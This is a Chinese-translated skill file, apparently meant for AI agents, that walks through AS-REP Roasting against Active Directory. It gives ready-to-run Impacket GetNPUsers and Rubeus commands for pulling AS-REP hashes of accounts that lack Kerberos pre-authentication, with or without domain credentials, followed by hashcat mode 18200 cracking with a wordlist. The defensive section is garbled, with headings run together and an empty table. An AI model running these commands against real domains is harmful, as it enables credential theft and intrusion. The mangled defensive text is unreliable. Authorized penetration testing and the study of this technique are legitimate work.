---
name: ad-asreproast-attack
title: AS-REP Roasting 攻击
description: 利用 AS-REP Roasting 攻击 Active Directory 环境。本技能详细说明如何识别设置了“不要求 Kerberos 预认证”（DONT_REQ_PREAUTH）属性的用户账户，在无需密码的情况下请求其 AS-REP 票据，并离线破解加密部分以恢复明文凭据。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [active-directory, kerberos, asreproast, credential-access, impacket, hashcat]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-asreproast-attack/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AS-REP Roasting 攻击

## 使用场景
- 在 Active Directory 渗透测试的早期阶段，尝试获取初始域用户访问权限，或试图通过破解服务账户或管理员账户的密码来提升权限时。
- 该攻击*不*需要有效的域用户账户即可执行，只需对域控制器的网络访问以及一份有效用户名列表。（或者，如果你*拥有*域账户，可以自动通过 LDAP 查询存在漏洞的用户）。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别存在漏洞的账户（具备域访问权限）

如果你已经拥有一个低权限域账户，可以通过查询 LDAP 找到启用了 `DONT_REQ_PREAUTH` 的账户。

```bash
# 概念：使用 Impacket 查询 AD 并为存在漏洞的账户请求 TGT impacket-GetNPUsers target.local/low_priv_user:Password123! -request -format hashcat -outputfile asrep_hashes.txt
```

### 阶段 2：定向提取（无域访问权限）

如果你只有用户名列表而没有域凭据，可以尝试针对域控制器进行盲目的 roasting。

```bash
# impacket-GetNPUsers target.local/ -usersfile users.txt -format hashcat -dc-ip 192.168.1.10 -outputfile asrep_hashes.txt
```

### 阶段 3：从 Windows 主机提取哈希（Rubeus）

```powershell
# Rubeus.exe asreproast /format:hashcat /outfile:hashes.txt
```

### 阶段 4：离线密码破解

从 `asrep_hashes.txt` 中提取哈希，并用 Hashcat 运行。
AS-REP Roast 的 Hashcat 模式为 `18200`（Kerberos 5, etype 23, AS-REP）。

```bash
# hashcat -m 18200 -a 0 asrep_hashes.txt rockyou.txt --force
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify AD Target ] --> B{Have Valid AD Credentials? ]}
    B -->|Yes| C[LDAP Query DONT_REQ_PREAUTH ]
    B -->|No| D[Brute Force Users List ]
    C --> E[Extract & Crack Hash ]
    D --> E
```

## 🔵 蓝队检测与防御
- **审计账户策略**：**监控 Kerberos 事件 ID 4768**：**强密码策略**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Ad Asreproast Attack — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Impacket Docs: [GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
- SpecterOps: [Roasting AS-REPs](https://specterops.io/wp-content/uploads/sites/3/2019/11/Roasting_AS-REPs.pdf)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/active-directory/ad-asreproast-attack/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
